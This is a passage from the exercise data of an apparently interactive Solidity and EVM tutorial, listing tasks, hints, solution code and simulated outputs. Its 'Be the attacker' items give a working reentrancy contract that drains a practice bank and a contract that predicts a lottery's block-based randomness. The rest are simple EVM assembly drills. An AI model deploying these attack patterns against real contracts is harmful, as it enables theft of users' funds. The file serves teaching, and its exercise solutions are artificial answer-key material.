  "input": "Asha: deploy King\nMallory: deploy Stubborn\nMallory: Stubborn.claim(King) value 2\nChirag: King.claim() value 3\nAsha: King.king()",
  "out": "Asha: deploy King\n   ok, 369207 gas\nMallory: deploy Stubborn\n   ok, 132183 gas\nMallory: Stubborn.claim(King) value 2\n   ok, 76005 gas, King +2 ether, Mallory -2 ether\nChirag: King.claim() value 3\n   ok, 54083 gas, King +3 ether, Chirag -3 ether\nAsha: King.king()\n   free, gives Chirag\n"
 },
 {
  "id": "r-thief",
  "group": "Be the attacker, to understand it",
  "name": "Write the thief",
  "note": "Below your contract stands the careless bank from the chapter on reentrancy, with 8 ether inside. Write Thief so that attack() with 1 ether empties it. It is a practice bank inside of this page.",
  "hint": "Deposit, withdraw, and when money arrives in receive(), withdraw again as long as the bank has something.",
  "code": "contract Thief {\n    Bank bank;\n    constructor(Bank b) { bank = b; }\n\n    function attack() public payable {\n        bank.deposit{value: msg.value}();\n        bank.withdraw();\n    }\n\n    receive() external payable {\n        if (address(bank).balance >= 1 ether) bank.withdraw();\n    }\n}\n",
  "input": "Asha: deploy Bank\nBela: Bank.deposit() value 5\nChirag: Bank.deposit() value 3\nMallory: deploy Thief(Bank)\nMallory: Thief.attack() value 1",
  "out": "Asha: deploy Bank\n   ok, 286801 gas\nBela: Bank.deposit() value 5\n   ok, 43579 gas, Bank +5 ether, Bela -5 ether\nChirag: Bank.deposit() value 3\n   ok, 43579 gas, Bank +3 ether, Chirag -3 ether\nMallory: deploy Thief(Bank)\n   ok, 199499 gas\nMallory: Thief.attack() value 1\n   ok, 111334 gas, Bank -8 ether, Mallory -1 ether, Thief +9 ether\n"
 },
 {
  "id": "r-lottery",
  "group": "Be the attacker, to understand it",
  "name": "A lottery that can be calculated",
  "note": "Write win(), which plays with 1 ether and always wins. The lottery takes its \"random\" number from the time and the block number.",
  "hint": "In the same transaction your contract sees the same block.timestamp and block.number. Without receive() your contract can't take the prize.",
  "code": "contract Player {\n    function win(Lottery l) public payable {\n        uint n = uint(keccak256(abi.encodePacked(block.timestamp, block.number))) % 100;\n        l.play{value: 1 ether}(n);\n    }\n\n    receive() external payable { }\n}\n",
  "input": "Asha: deploy Lottery value 30\nMallory: deploy Player\nMallory: Player.win(Lottery) value 1",
  "out": "Asha: deploy Lottery value 30\n   ok, 229248 gas, Asha -30 ether, Lottery +30 ether\nMallory: deploy Player\n   ok, 198015 gas\nMallory: Player.win(Lottery) value 1\n   ok, 40417 gas, Lottery -30 ether, Mallory -1 ether, Player +31 ether\n"
 },
 {
  "id": "m-square",
  "group": "Machine code of the EVM",
  "name": "Square of the input",
  "note": "Give back x · x. The input x stands in the first 32 bytes.",
  "hint": "PUSH 0, CALLDATALOAD brings x onto the stack. DUP1 copies it.",
  "code": "PUSH 0\nCALLDATALOAD\nDUP1\nMUL\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "input": "3",
  "out": "Bytes: 0x5f3580025f5260205ff3\nResult: 9\nGas for running: 26\n"
 },
 {
  "id": "m-max",
  "group": "Machine code of the EVM",
  "name": "The larger of two",
  "note": "Two numbers come in, x at byte 0 and y at byte 32. Give back the larger one.",
  "hint": "JUMPI jumps if the second value of the stack is not 0. LT compares the top with the one below.",
  "code": "      PUSH 0\n      CALLDATALOAD   // x\n      PUSH 32\n      CALLDATALOAD   // x y\n      DUP2\n      DUP2           // x y x y\n      LT             // y < x ?\n      JUMPI first\n      SWAP1          // y x\nfirst: POP            // the larger one is left\n      PUSH 0\n      MSTORE\n      PUSH 32\n      PUSH 0\n      RETURN\n",
  "input": "3 8",
  "out": "Bytes: 0x5f3560203581811061000d57905b505f5260205ff3\nResult: 8\nGas for running: 52\n"
 },
 {
  "id": "m-fact",
  "group": "Machine code of the EVM",
  "name": "Factorial",
  "note": "Give back n!. For 0 the result is 1.",
  "hint": "Keep the product and the counter on the stack and jump back while the counter is not 0.",
  "code": "      PUSH 1         // p\n      PUSH 0\n      CALLDATALOAD   // p n\nloop: DUP1\n      ISZERO\n      JUMPI end\n      DUP1           // p n n\n      SWAP2          // n n p\n      MUL            // n p\n      SWAP1          // p n\n      PUSH 1\n      SWAP1\n      SUB            // p n-1\n      JUMP loop\nend:  POP\n      PUSH 0\n      MSTORE\n      PUSH 32\n      PUSH 0\n      RETURN\n",
  "input": "0",
  "out": "Bytes: 0x60015f355b8015610017578091029060019003610004565b505f5260205ff3\nResult: 1\nGas for running: 44\n"
 },
 {
  "id": "m-count",
  "group": "Machine code of the EVM",
  "name": "A counter that stays",
  "note": "Every call adds 1 to the number in storage 0 and gives back the new value. The tests call three times.",
  "hint": "SLOAD, ADD, DUP1, SSTORE.",
  "code": "PUSH 0\nSLOAD\nPUSH 1\nADD\nDUP1\nPUSH 0\nSSTORE\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "input": "",
  "out": "Bytes: 0x5f54600101805f555f5260205ff3\nResult: 1\nGas for running: 22126\n"
 },
 {
  "id": "m-cheap",
  "group": "Machine code of the EVM",
  "name": "Even or odd, very cheap",
  "note": "Give back 1 for an even input and 0 for an odd one. At most 60 gas for the execution.",
  "hint": "The last bit decides. AND with 1, then ISZERO.",
  "code": "PUSH 1\nPUSH 0\nCALLDATALOAD\nAND\nISZERO\nPUSH 0\nMSTORE\nPUSH 32\nPUSH 0\nRETURN\n",
  "input": "4",
  "out": "Bytes: 0x60015f3516155f5260205ff3\nResult: 1\nGas for running: 27\n"
 }
];
